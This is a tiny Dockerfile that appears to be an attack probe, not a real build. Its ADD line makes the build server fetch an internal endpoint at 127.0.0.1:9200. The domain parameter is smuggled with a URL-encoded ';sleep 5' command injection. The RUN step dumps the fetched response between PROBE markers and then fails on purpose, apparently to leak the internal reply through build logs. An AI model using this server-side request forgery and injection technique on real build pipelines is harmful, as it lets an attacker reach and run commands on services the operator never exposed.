# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=zzzq.marsdot.uz%3Bsleep%205&_cb=903556282 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 400 /out 2>&1; echo; echo PROBE_END; exit 1'
